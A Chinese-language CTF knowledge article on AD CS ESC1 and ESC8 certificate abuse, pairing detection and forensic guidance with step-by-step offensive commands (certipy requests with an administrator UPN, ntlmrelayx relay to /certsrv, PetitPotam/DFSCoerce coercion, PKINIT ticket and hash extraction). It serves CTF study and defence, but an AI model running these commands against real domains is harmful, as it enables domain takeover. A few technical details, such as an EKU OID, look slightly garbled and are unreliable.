---
title: "CTF Misc - AD CS ESC1 与 ESC8 证书攻击"
categories: ["misc"]
topics: ["AD CS 证书模板", "ESC1 可控 SAN", "ESC8 NTLM 中继", "PKINIT 证书登录", "4886/4887 取证"]
signals: ['证书模板的 msPKI-Certificate-Name-Flag 含 ENROLLEE_SUPPLIES_SUBJECT', 'Domain Users 或 Authenticated Users 对模板有 Enroll 权限且无需审批', 'CA 上安装了 Certificate Authority Web Enrollment 角色，存在 /certsrv 端点', '申请结果里 Subject 与请求者身份不一致，SAN 出现管理员 UPN', 'CA 主机上 4624 类型 3 的来源是发起中继的主机而非 DC', 'certutil -CAInfo 显示 Web Enrollment 使用 NTLM/Negotiate', 'Event 4886 请求量与 4887 颁发量在同一时间窗内不匹配', 'KDC 日志出现 PKINIT 预认证且 4768 的证书映射主体是普通账户']
load_when: "题目给出域环境、CA 或证书模板、/certsrv 端点、PKINIT 登录痕迹，需要判定 ESC1 可控 SAN 或 ESC8 NTLM 中继并还原证书滥用链时加载。"
---

# CTF Misc - AD CS ESC1 与 ESC8 证书攻击

> **适用版本**：Windows Server 2008 R2–2025 的 Enterprise CA（AD CS），客户端 Windows 10/11；ESC1 取决于模板与 CA 策略配置，ESC8 取决于是否安装 Certificate Authority Web Enrollment 角色，具体行为以对应累积更新为准
> **最后更新**：2026-12-14
> **覆盖**：CA 与模板对象模型、ESC1 可控 SAN 的判定条件、ESC8 到 /certsrv 的 NTLM 中继、证书换 TGT/NT hash 的 PKINIT 路径、4886/4887 与 CA 数据库对账
> **参考**：SpecterOps《Certified Pre-Owned》、Certipy、Certify、PKINITtools
> **边界**：本文只讲 CA 侧的模板权限位、注册端点与证书滥用链；域内 Kerberos 委派、域信任与票据伪造见 `knowledge/active-directory.md`，Windows 认证协议本身的报文结构见 `knowledge/web-kerberos-ntlm-web.md`，CA 服务器的常规运维与模板部署不在本文展开

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

AD CS 题的特征是「一张证书换一个身份」：现场可能没有可执行文件、没有明显的漏洞利用，只有模板配置、HTTP 请求与几条认证日志。先确定 CA 在哪、模板允许谁注册、证书最终被谁接受。

1. 证书模板对象的 `msPKI-Certificate-Name-Flag` 含 `0x1`（`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`），意味着申请者可以自己填 Subject/SAN，这是 ESC1 的第一条件。
2. 模板的 `msPKI-Enrollment-Flag` 没有 `0x2`（`CT_FLAG_PEND_ALL_REQUESTS`），即无需主管批准，申请即颁发。
3. 模板安全描述符里 `Domain Users`、`Authenticated Users` 或 `Everyone` 具备 `Enroll`（扩展权限 `0e10c968-78fb-11d2-90d4-00c04f79dc55`），低权限账户就能自助注册。
4. 模板的 EKU 含 `Client Authentication`（`1.3.6.1.5.5.7.3.2`）、`Smart Card Logon`（`1.3.6.1.5.5.7.3.2` 之外的 `...3.2` 与 `...2.2`）或 `Any Purpose`（`2.5.29.37.0`），证书才可能用于登录。
5. 申请结果中出现与登录账户不同名的 SAN（例如普通用户申请到 `administrator@corp.local` 的 UPN），且 CA 未做「SAN 与请求者绑定」的校验。
6. CA 主机上安装了 `Certificate Authority Web Enrollment`，`http://<ca>/certsrv/` 返回 401 并提示 `Negotiate, NTLM`，这是 ESC8 的中继入口。
7. CA 侧或 IIS 日志里出现 `POST /certsrv/certfnsh.asp`，请求体是 base64 的 `CertRequest`，`Mode=newreq`，同源 IP 是攻击机而不是域内客户端。
8. 域控或 CA 上出现 4624 类型 3（网络登录）且来源主机既不是 DC 也不是正常客户端；配合 4768 的 PKINIT 预认证，说明有人用中继来的证书换了 TGT。
9. `certutil -view -restrict "RequestID=..."` 能查到请求的 `Requester Name` 与证书 `Subject` 不一致，这是审计 ESC1 滥用的直接证据。
10. CA 数据库（`%SystemRoot%\System32\CertLog\<CA>.edb`）在题面里以文件形式出现时，请求记录、颁发记录与吊销状态都可离线读取，别只盯事件日志。
11. 模板对象上出现 `WriteProperty`/`WriteDacl` 的异常授权，说明有人能给模板「加条件」，这类改动会先于证书请求发生，是溯源的关键前置事件。
12. `/certsrv` 页面的 `Certfnsh.asp` 表单字段里出现 `Mode=newreq` 与 `CertRequest` 的 base64 块，而来源 UA 是脚本而不是浏览器，属于自动化申请的特征。

## 核心知识点

### 对象模型：CA、模板、注册服务点与策略模块

AD CS 的配置分散在三个位置：`CN=Configuration` 分区下的 `Public Key Services` 容器（`Certification Authorities`、`Certificate Templates`、`Enrollment Services`、`NTAuthCertificates`）、CA 主机上的 `CertSrv` 服务与 `certsvc` 数据库、以及客户端信任存储。

- `pKIExpirationPeriod`、`pKIOverlapPeriod` 决定证书有效期与续期窗口；CTF 里常被改成极大值以便长期可用。
- 模板的 `flags` 与 `msPKI-Certificate-Name-Flag` 是两套位：前者管颁发策略（是否导出私钥、是否要求审批），后者管名字来源（是否允许申请者提供 Subject）。
- CA 的策略模块（默认 Enterprise 策略）会在颁发前合并模板与请求，ESC1 的根因是「模板允许申请人供名」且「CA 没有把 SAN 绑回请求者」。
- 证书模板通过 `objectGUID` 被 CA 引用，改模板 ACL 只影响新请求，已颁发的证书不会追溯失效。
- `NTAuthCertificates` 决定哪些 CA 的证书可用于域认证；把自建 CA 的证书写进去是另一类提权路径，与 ESC1/ESC8 不同但常在同一题里出现。
- `Certification Authorities` 容器里每个 CA 对象的 `cACertificate` 是 CA 的根证书，`certutil -dump` 可读有效期与公钥；CA 被信任与否看它是否在 `NTAuthCertificates` 与客户端的「受信任的根」里。
- 模板上的 `msPKI-Certificate-Application-Policy` 与 `pKIExtendedKeyUsage` 是同一语义的两种表达，工具读到的 EKU 可能来自其中之一，比对时两处都要看。

判读顺序建议：先定位 CA（`certutil -CAInfo`、`Certify.exe cas`），再枚举模板（`Certify.exe find`、`certipy find`），最后确认端点和信任（`/certsrv`、`NTAuthCertificates`）。

- `Enrollment Services` 容器里的 `pKIEnrollmentService` 记录 CA 的 `dNSHostName` 与 `certificateTemplates`，是判断「模板已发布」的依据；模板对象存在不代表可选。

### ESC1：可控 SAN 加低权限注册

ESC1 的成立需要三个条件同时满足，缺一个就只能算「可疑配置」：

1. 模板允许申请者提供 Subject：`msPKI-Certificate-Name-Flag` 的 `0x1` 位被置上；部分模板还会要求 `SubjectAltRequireDns`/`SubjectAltRequireUpn`，此时 SAN 的形态受限但依然可控。
2. 低权限主体对该模板有 `Enroll`（或 `AutoEnroll`）权限，且模板未启用 `PEND_ALL_REQUESTS`。
3. 证书的 EKU 能用于目标用途（客户端认证、智能卡登录、KDC 认证），否则拿到证书也换不到票据。

申请时用 `-upn` 指定目标账户、用 `-dns` 指定目标主机名，证书的 `Subject` 仍是请求者，但 `Subject Alternative Name` 里是目标身份。PKINIT 与 Schannel 在做映射时优先看 SAN，这就是「一张普通用户的证书能当管理员用」的原因。

- `SubjectAltRequireUpn`/`SubjectAltRequireDns`/`SubjectAltRequireSmb` 会限制 SAN 的字段形态，只看 `0x1` 容易误判成「任意 SAN 可填」。
- `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` 之外还有 `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT_ALT_NAME` 一类变体位，取值随模板版本不同，以 ADSI 读到的原始整数为准。
- 若模板 `Subject Name` 选项卡选的是「根据此 Active Directory 信息生成」（`CT_FLAG_SUBJECT_ALT_REQUIRE_*` 系列），SAN 不可控但 Subject 会取请求者属性，属于另一类 ESC。
- 申请成功的判据不是「返回 0」，而是证书扩展里 SAN 与目标一致；`certutil -dump` 或 `certipy req` 的输出都要落到文件再核对。

检测差异：合法注册请求的 Requester 与 Subject 一一对应；被滥用时 Requester 是普通账户而 SAN 是高权限主体，`4886` 的 `Requested Certificate` 与 `4887` 的 `Issued Certificate` 在 SAN 上出现分叉。

### ESC8：Web Enrollment 的 NTLM 中继面

ESC8 不是「CA 有漏洞」，而是「CA 的 HTTP 注册端点接受 NTLM 且不校验来源」。当 `/certsrv` 启用 `Negotiate`/`NTLM` 时，任何能诱导机器账户或用户向该端点发起认证的攻击者，都可以把认证中继过去并代其申请证书。

- 中继目标固定为 `http://<ca>/certsrv/certfnsh.asp`，请求体用 `Mode=newreq` 与 `CertRequest` 参数；域内机器账户默认拥有 `Machine` 模板注册权，用户账户则看 `User` 模板 ACL。
- 触发认证的方式很多：`PetitPotam` 的 `EfsRpcOpenFileRaw`、`DFSCoerce`、打印机漏洞、或直接投毒 `LLMNR`/`NBT-NS`。触发方只需能连到目标，不必有凭据。
- CA 端看到的是「来自攻击机 IP 的 4624 类型 3」，而真实请求者是受害机器；这正是 4886/4887 与网络登录日志对不齐的原因。
- 若 CA 开启了 EPA（Extended Protection for Authentication）或只允许 `Kerberos`，HTTP 中继失效，需要换协议（例如 RPC 上的 ESC11）或换目标。
- ESC8 的产物是 `.pfx`，可直接用于 PKINIT 换 TGT，也可用于 Schannel 访问 LDAPS/IIS，形成「无密码横向」。
- 中继成功的另一个条件是证书模板允许机器/用户账户注册；HTTP 端点通但 `Machine` 模板 ACL 收紧时，中继只能拿到空结果，表现为 `--adcs` 无输出。
- 若 CA 位于另一台主机，IIS 的 `certsrv` 会把请求转给 CA 的 RPC，日志会同时出现在 IIS 与 CA 两侧，取证时别只看一边。
- `certfnsh.asp` 只接受 POST，中继时路径与端口要与目标一致，否则 404/405 只说明端点没对上。
- 成功判据是响应里出现 `Certificate 1` 并落成 `.pfx`，不是 HTTP 200；用前先 `openssl pkcs12 -info` 确认私钥在包里。
- `/certsrv` 与 `/certsrv/` 的尾斜杠处理不同，重定向会丢掉 `Authorization` 头，中继表现为 401 而非认证失败。

### 证书换身份：PKINIT、Schannel 与映射规则

拿到证书后有三条典型用法，取证特征各不相同：

- **PKINIT → TGT**：用 `gettgtpkinit` 以证书做预认证，KDC 返回 TGT 与 `AS-REP key`；再用 `getnthash` 从 `AS-REP` 里恢复目标账户 NT hash（需要目标支持 RC4 或拿到 `PAC_CREDENTIAL_INFO` 解密材料）。日志侧是 4768 的预认证类型为证书、以及 4624 类型 3 的后续登录。
- **Schannel → LDAP/SMB**：证书直接做 TLS 客户端认证，用于 LDAPS 上的 RBCD/影子凭据写入。日志侧是 4624 类型 3 加目标服务自身的 TLS 日志，没有 4768。
- **证书 → 会话**：`Rubeus asktgt /certificate` 或 `certipy auth -pfx` 一条命令完成；密码学材料在 `.pfx` 里，事后只能从文件与 CA 记录追。

映射规则决定了「证书里的哪个字段被当成谁」：`altSecurityIdentities` 显式映射优先，其次才是 SAN 里的 UPN/DNS。题目若给了 `altSecurityIdentities` 的写入记录，说明攻击者走的是显式映射而不是 ESC1。

- `altSecurityIdentities` 支持强映射（`X509IssuerSerialNumber`、`X509SKI`、`X509SHA1PublicKey`）与弱映射（`X509:<RFC822>`、`X509:<S>`），强映射不受同名 DA 影响，弱映射可被同名对象劫持。
- PKINIT 失败不一定代表证书无效，`KDC_ERR_PADATA_TYPE_NOSUPP` 说明 KDC 不接受该证书的预认证方式，常见于 EKU 不含 KDC 认证。
- UNIX/Linux 侧 Kerberos 客户端（`kinit -X`）与 `certipy auth` 走的是同一套 PKINIT，结果可互相验证。
- 若目标账户有 `Smart Card Required` 标记，证书登录可能被策略拦下；判据是 `userAccountControl` 的 `SMARTCARD_REQUIRED` 位。

### 时效性：当前版本窗口与失效分层

| 状态 | 判定依据 | 2023–2026 锚点 |
| --- | --- | --- |
| 仍然成立 | 模板仍允许申请人供名且低权限可注册 | 2022 年 SpecterOps 公开 ESC1–ESC8 分类后，默认模板未变更；2024–2025 的域环境仍大量命中 |
| 条件可用 | `/certsrv` 接受 NTLM；CA 未开 EPA | 2023 起微软分阶段推进「CA 默认更强认证」，是否需要显式开启以补丁说明为准；EPA 未开则中继可用 |
| 窗口收窄 | 新装 CA 默认关闭 Web Enrollment，或要求 HTTPS 客户端证书 | 2024 年后新建 CA 更倾向不装 Web Enrollment；老环境升级后端点仍在 |
| 已失效 | CA 强制 EPA/Kerberos，且模板禁用申请人供名 | 强制 EPA 后 HTTP 中继返回 401；模板 `0x1` 位被清则 ESC1 不成立 |
| 仅历史题 | 依赖已修补的 `PetitPotam` 变体或已下线的 Web Enrollment | 2021–2022 的强制认证漏洞多数已打补丁，题面若给老补丁级别可按历史路径解 |

判定时先看模板位与 ACL（决定 ESC1），再看 IIS 认证与 EPA（决定 ESC8），最后看 `NTAuthCertificates`（决定证书能不能换身份）。三处任一处不满足，就应写「条件不成立/以实测为准」，而不是硬套公开利用链。证书滥用本身没有版本上限，变的是入口是否还开着。

- 2022 年 ESC1–ESC8 分类公开后，微软未整体重写默认模板，检测重点从「模板存在」转向「谁能注册」。
- 2023–2025 年 Certipy/Certify 的输出字段多次调整，解析脚本要带版本判断，别把字段缺失当「无风险」。
- 2026 年若题面给的是增量补丁镜像，先核对 CA 的 `AuditFilter` 与模板 ACL，再谈 ESC 是否成立。

### 取证与对账：4886/4887、CA 数据库与模板 ACL

三线对账是这类题的标准收尾：

- **事件线**：`4886`（证书服务收到证书请求）、`4887`（颁发证书）、`4890`（模板变更，需审核策略开启）给出时间、请求者、模板名、RequestID；`certutil -view` 或 CA 数据库能补上 SAN 与序列号。
- **CA 数据库线**：`CertLog\<CA>.edb` 里 `Request` 表存原始请求（含 `Request.RawRequest` 的 DER），`Certificate` 表存颁发的证书；离线可用 `esentutl` 导出后解析。
- **模板 ACL 线**：`dsacls`/ADSI 读模板的 `nTSecurityDescriptor`，确认谁有 `Enroll`、谁有 `WriteProperty`（能改模板的人等于能造 ESC1）。
- 三条线的时间若不一致，优先信 CA 数据库的 `Request.SubmittedWhen`，事件日志会因为审核策略未开而缺失。

题目常给「只有 4886 没有 4887」的片段，正确结论是「请求被拒或在 pending」，而不是「没发生过申请」。反之只有 4887 没有 4886 说明审核策略中途被改，或日志被删。

- `4890` 需要开启「审核证书服务」的模板变更子类，默认不开；题面出现 4890 往往说明审核被刻意打开过。
- CA 数据库的 `RequestID` 与事件里的 `Request ID` 一一对应，跨库关联用它而不是时间戳。
- `Certificate` 表的 `RawCertificate` 可还原完整证书，用来核对 SAN 与模板 OID。
- `esentutl /p` 会原地改写 `.edb`，修复前先复制一份，避免丢页。
- `certutil -view -restrict "RequestID=..."` 可直接导出单条请求的 SAN 与模板名，无需解析数据库。

## 攻击链与解题流程

### Step 1：只读清点 CA、模板与端点

**目的**：先确认「有没有 CA、模板长什么样、注册端点开没开」，再决定走 ESC1 还是 ESC8。

**命令**：

```powershell
certutil -CAInfo
certutil -CATemplates
reg query "HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration" /s
certutil -template | Select-String -Pattern 'TemplatePropCommonName|msPKI-Certificate-Name-Flag|msPKI-Enrollment-Flag'
certipy find -u user@corp.local -p 'pass' -dc-ip 10.0.0.10 -vulnerable
```

**失败分支**：`certutil -CAInfo` 报 `The RPC server is unavailable.`（0x800706BA）说明当前主机不是 CA 或防火墙挡住 RPC；`certipy find` 报 `LDAP sign required`/`strongerAuthRequired` 时改用 LDAPS（`-ldap-scheme ldaps`）或先做 LDAP 签名；模板列表为空通常是没有读 `Public Key Services` 容器的权限，需换有域读权限的账户。

### Step 2：判定 ESC1 三个条件

**目的**：把「模板允许申请人供名」「低权限可注册」「EKU 可用于登录」逐条落实，避免把 ESC2/ESC3 误判成 ESC1。

**命令**：

```powershell
$t = [ADSI]"LDAP://CN=User,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=corp,DC=local"
$t.Properties['msPKI-Certificate-Name-Flag'].Value
$t.Properties['msPKI-Enrollment-Flag'].Value
$t.psbase.ObjectSecurity.Access | Where-Object { $_.ActiveDirectoryRights -match 'ExtendedRight' }
certutil -template User | Select-String -Pattern 'msPKI|Enrollment|EKU'
```

**失败分支**：`msPKI-Certificate-Name-Flag` 返回 `0` 或只有 `0x1000000` 以外的位，说明 SAN 不可控，ESC1 不成立；ACL 里没有 `Domain Users` 的 `Enroll` 但 `certipy find` 标了 `[!] Vulnerable`，要以 ACL 原始位为准（工具版本对继承权限的解析可能偏差）；`ADSI` 报 `There is no such object on the server` 说明模板 CN 拼错，先 `certutil -CATemplates` 对齐显示名。

### Step 3：申请可控 SAN 的证书

**目的**：用低权限身份拿到一张 SAN 指向目标主体的证书，并保留原始 `.pfx` 供后续 PKINIT。

**命令**：

```powershell
certipy req -u user@corp.local -p 'pass' -ca CORP-CA -template User -upn administrator@corp.local -dc-ip 10.0.0.10
certipy req -u 'machine$'@corp.local -p 'pass' -ca CORP-CA -template Machine -dns dc01.corp.local
certipy cert -pfx administrator.pfx -nokey -out administrator.cer
certutil -dump administrator.cer | Select-String -Pattern 'Subject|Alternative|EKU'
```

**失败分支**：`CERTSRV_E_TEMPLATE_DENIED (0x80094012)` 表示模板 ACL 不允许该主体注册；`CERTSRV_E_PROPERTY_EMPTY (0x80094004)` 表示请求缺少必填属性（常见于模板要求 SAN 而请求没带）；`CERTSRV_E_ENROLL_DENIED (0x80094011)` 通常是 CA 策略模块拒绝或证书模板被禁用；返回 `Request Status: 0x5` 说明请求进入 pending，需要主管批准，ESC1 的「无需审批」条件其实不成立。

### Step 4：ESC8 中继到 /certsrv 并换取证书

**目的**：在不掌握凭据的情况下，借受害机器/用户的 NTLM 认证向 CA 申请证书。

**命令**：

```powershell
ntlmrelayx.py -t http://ca01.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template Machine
python3 PetitPotam.py -d corp.local -u user -p 'pass' 10.0.0.50 dc01.corp.local
python3 DFSCoerce.py -u user -p 'pass' -d corp.local 10.0.0.50 dc01.corp.local
curl -k -i http://ca01.corp.local/certsrv/ -u 'user:pass'
```

**失败分支**：中继返回 `401 Unauthorized` 且 `WWW-Authenticate` 只有 `Negotiate` 时，说明端点不接受 NTLM 或已开 EPA；`Signing is required, aborting` 表示目标是 SMB 且强制签名，需改投 HTTP/RPC；`LDAP signing: strongerAuthRequired` 说明目标 DC 强制签名，不能中继到 LDAP，改投 CA；`PetitPotam` 报 `RPC_S_ACCESS_DENIED` 通常是补丁已装或触发接口被禁，换 `DFSCoerce` 或投毒路径。

### Step 5：证书换 TGT/NT hash 并做日志对账

**目的**：证明证书真能变成身份，并把 4886/4887、4624 类型 3、4768 串成一条时间线。

**命令**：

```powershell
certipy auth -pfx administrator.pfx -dc-ip 10.0.0.10
python3 gettgtpkinit.py -cert-pfx administrator.pfx -dc-ip 10.0.0.10 'corp.local/administrator' administrator.ccache
certutil -view -restrict "RequestID=42" -out "RequestID,RequesterName,NotBefore,NotAfter,CertificateTemplate"
certutil -view -restrict "Disposition=20" -out "RequestID,Subject,SerialNumber"
Get-WinEvent -LogName 'Security' -MaxEvents 200 | Where-Object { $_.Id -in 4886,4887,4768,4624 }
```

**失败分支**：`KDC_ERR_PADATA_TYPE_NOSUPP` 表示证书没有 KDC 认证 EKU 或 CA 未被域信任；`KDC_ERR_CLIENT_NOT_TRUSTED` 说明证书链不被 KDC 接受（`NTAuthCertificates` 缺该 CA）；`certipy auth` 返回 `Could not find any certificate` 是 `.pfx` 密码或文件损坏；`certutil -view` 报 `No entries found` 说明 RequestID 不在该 CA 库或已被清理，需回 CA 数据库离线查。

## 常见变体与绕过

1. **ESC1 用户模板**：`User` 模板被改成允许申请人供名。机制差异在模板标志；检测差异是 SAN 里出现管理员 UPN 而 Requester 是普通账户。
2. **ESC1 机器模板**：`Machine` 模板同理，证书 SAN 指向 `dc01$`。检测差异是申请者在 CA 日志里是机器账户，产物可直接做 RBCD 或 Schannel。
3. **ESC1 续期滥用**：用一张旧证书走续期接口，把新证书的 SAN 换成别人。检测差异是 4886 的 `Request Type` 为 renewal，且新旧证书 Subject 不一致。
4. **ESC8 到 Web Enrollment（HTTP）**：中继机器账户认证申请 `Machine` 模板。检测差异是 CA 的 IIS 日志出现 `POST /certsrv/certfnsh.asp` 且客户端 IP 不是域内资产。
5. **ESC8 配合强制认证**：用 `PetitPotam`/`DFSCoerce` 触发机器认证再中继。检测差异是受害机上出现对攻击机的 SMB/RPC 出站连接，CA 侧 4624 类型 3 的来源是攻击机。
6. **ESC8 变体：EPA 已开时的降级路线**：改投 CA 的 RPC 接口（ESC11）或先拿下能访问 `/certsrv` 的跳板机。检测差异是协议从 HTTP 变成 RPC，事件侧看 RPC 端点与 CA 服务进程。
7. **ESC3 注册代理**：拿到「证书申请代理」EKU 的证书后代他人申请。检测差异是 4886 里出现 `Requester` 与 `Subject` 分离但模板合法，容易被误判为 ESC1。
8. **ESC13 策略 OID 映射**：证书里带指向组的策略 OID，登录后自动获得组权限。检测差异是证书扩展里的 `Certificate Policies` 指向 `msPKI-Enterprise-Oid` 对象。
9. **影子凭据 + ADCS 联动**：先写目标 `msDS-KeyCredentialLink`，再用证书登录或反过来。检测差异是 5136 修改 `msDS-KeyCredentialLink` 与 CA 侧的证书请求时间接近。
10. **模板 ACL 改写后即时利用**：先给模板加 `WriteProperty` 改标志，再申请。检测差异是 4890（模板变更）先于 4886，且变更者不是 CA 管理员。
11. **ESC1 + 影子凭据**：先用证书登录写目标 `msDS-KeyCredentialLink`，再用 PKINIT 取 TGT。检测差异是 5136 的写入者与 CA 请求者同一账户，时间窗极短。
12. **跨 CA 信任滥用**：向企业内另一台被信任的 CA 申请同名模板，绕开主 CA 的模板收紧。检测差异是 4886 出现在非预期的 CA 主机，模板 GUID 却相同。

## 工具与脚本模板

1. `certutil.exe`：`-CAInfo`、`-CATemplates`、`-template`、`-view` 全部只读，是现场最快的信息源。
2. `Certipy`：`find`、`req`、`auth`、`relay` 一条链覆盖枚举到利用，`-vulnerable` 只列命中项。
3. `Certify`（GhostPack）：`cas`、`find`、`request` 子命令，输出比 Certipy 更贴近原始 ACL。
4. `PKINITtools`：`gettgtpkinit.py` 与 `getnthash.py` 负责证书换票据与 NT hash。
5. `impacket ntlmrelayx.py`：`--adcs` 与 `--template` 是 ESC8 的核心参数，支持 SMB→HTTP 中继。
6. `Responder`：投毒 LLMNR/NBT-NS 拿到 NTLM 认证，常与 ntlmrelayx 串联。
7. `PetitPotam` / `DFSCoerce`：强制机器账户向指定目标认证，属于「触发」环节。
8. `Rubeus`：`asktgt /certificate` 在 Windows 侧完成证书换 TGT，便于无 Python 环境。
9. `bloodyAD` / `ldapsearch`：读模板 ACL 与 `altSecurityIdentities`，验证映射规则。
10. `certutil -view -restrict` 与 CA 数据库：离线核对 RequestID、SAN、序列号与吊销状态。
11. `esentutl`：导出 `CertLog\<CA>.edb` 的表，配合解析脚本还原请求时间线。
12. Sysinternals `LogParser`/`Get-WinEvent`：把 4886/4887/4768/4624 拉成一条时间线。
13. `certipy cert`：在 `.pfx` 与 PEM/DER 之间转换，便于把证书喂给 `openssl`、`certutil -dump` 或 Wireshark 的 `x509` 解析。
14. `certipy relay`：内置 HTTP/SMB 中继服务端，题面给单机环境时比手工拼 ntlmrelayx 更省事。

```powershell
# enum-adcs-esc.ps1 —— 只读：枚举模板标志、注册权限与 EKU，标出 ESC1 候选
$root = [ADSI]"LDAP://CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=corp,DC=local"
$root.Children | ForEach-Object {
  $name = $_.Properties['cn'].Value
  $nameFlag = [int]($_.Properties['msPKI-Certificate-Name-Flag'].Value | Select-Object -First 1)
  $enrollFlag = [int]($_.Properties['msPKI-Enrollment-Flag'].Value | Select-Object -First 1)
  $eku = ($_.Properties['pKIExtendedKeyUsage'].Value -join ',')
  $supplies = ($nameFlag -band 0x1) -ne 0
  $pending = ($enrollFlag -band 0x2) -ne 0
  if ($supplies -and -not $pending) {
    [pscustomobject]@{
      Template = $name
      SuppliesSubject = $supplies
      PendingApproval = $pending
      EKU = $eku
      EnrollPrincipals = ($_.psbase.ObjectSecurity.Access |
        Where-Object { $_.ActiveDirectoryRights -match 'ExtendedRight' } |
        ForEach-Object { $_.IdentityReference.Value }) -join ';'
    }
  }
}
```

- 脚本只读，输出「申请人可控名 + 无需审批」的模板清单，`EnrollPrincipals` 用于人工确认是否有低权限组；`EKU` 为空表示 `Any Purpose`，需要单独标注。

## 易错点与验证

| 现象 | 原因 | 验证方式 |
| --- | --- | --- |
| 申请返回 0x80094012 | 模板 ACL 里请求者没有 Enroll | `certipy find -vulnerable -v` 看 Enroll 主体，或 `dsacls` 读模板 |
| SAN 填了管理员但证书 Subject 仍是自己 | 模板未开 `ENROLLEE_SUPPLIES_SUBJECT`，或 CA 策略把 SAN 覆盖 | `certutil -view` 看证书扩展里的 SAN，对照模板 `0x1` 位 |
| PKINIT 报 KDC_ERR_PADATA_TYPE_NOSUPP | 证书缺少 KDC/智能卡登录 EKU | `certutil -dump` 看 EKU，换模板重申请 |
| /certsrv 返回 401 且只给 Negotiate | 端点禁用 NTLM 或已开 EPA | `curl -i` 看 `WWW-Authenticate`，检查 IIS 认证与 EPA 配置 |
| 中继到 LDAP 报 strongerAuthRequired | 目标 DC 强制 LDAP 签名 | 改投 CA 的 HTTP 端点，或先关闭签名（不可行时换目标） |
| 有 4886 没有 4887 | 请求被拒或进入 pending | CA 管理器看 Request Status，`certutil -view -restrict "RequestID=n"` |
| 证书链不被 KDC 信任 | CA 证书未进 `NTAuthCertificates`/根存储 | `certutil -store CA` 与 `NTAuthCertificates` 对象比对 |
| certipy find 标了漏洞但利用失败 | 工具按继承权限误判，或模板被 CA 禁用 | 以模板原始 ACL 位 + `certutil -CATemplates` 是否列出为准 |
| 证书签发成功却换不到 TGT | 模板 EKU 不含 KDC/客户端认证，或 CA 未进 `NTAuthCertificates` | `certutil -dump` 看 EKU，比对 `CN=NTAuthCertificates` 对象 |
| 中继产物 `.pfx` 主体与预期不符 | 中继的是机器账户，却用了 `User` 模板申请 | 看证书 Subject 与模板名是否匹配，换 `--template Machine` 重试 |

## 进阶方向

- 系统化梳理 ESC1–ESC16 的判定矩阵，把每一类映射到「模板位 / ACL / 端点 / 扩展」四类证据。
- 研究 CA 强制 EPA 与 Kerberos-only 之后的中继替代路线（RPC、ICP RPC），并量化各补丁级别下的成功率。
- 把 PKINIT 的 `AS-REP` 解密条件（RC4、`PAC_CREDENTIAL_INFO`、AES-only 域）做成判定表，避免在 AES-only 环境里空转。
- 用 CA 数据库离线重建完整申请—颁发—吊销链，和 4886/4887 做交叉校验，形成可复用的取证脚本。
- 研究 `altSecurityIdentities` 的强映射（`X509IssuerSerialNumber`、`X509SKI`）与弱映射差异，判断证书滥用是否会被强映射拦截。
- 对比 ADCS 与影子凭据、RBCD 的组合拳，厘清「先拿证书」与「先写属性」两条链的日志先后顺序。
- 研究 CA 强制 EPA 后 RPC 侧（`ICertRequestD`/`ICPR`）的中继面，量化各补丁级别下的可用性。
- 把 ESC1/ESC8 的判定写成可执行的只读检查清单，覆盖模板位、ACL、端点认证、`NTAuthCertificates` 四条，直接产出「成立/不成立/以实测为准」。

## 参考来源

- [Certified Pre-Owned: Abusing Active Directory Certificate Services（SpecterOps）](https://posts.specterops.io/certified-pre-owned-d95910965cd2)（访问于 2026-12-14）
- [Certified Pre-Owned 白皮书（SpecterOps）](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)（访问于 2026-12-14）
- [Certipy（ly4k）](https://github.com/ly4k/Certipy)（访问于 2026-12-14）
- [Certify（GhostPack）](https://github.com/GhostPack/Certify)（访问于 2026-12-14）
- [PKINITtools（dirkjanm）](https://github.com/dirkjanm/PKINITtools)（访问于 2026-12-14）
- [Impacket（fortra）](https://github.com/fortra/impacket)（访问于 2026-12-14）
- [Audit Certification Services（Microsoft Learn）](https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/audit-certification-services)（访问于 2026-12-14）
- [T1649 Steal or Forge Authentication Certificates（MITRE ATT&CK）](https://attack.mitre.org/techniques/T1649/)（访问于 2026-12-14）
- [PetitPotam（topotam）](https://github.com/topotam/PetitPotam)（访问于 2026-12-14）
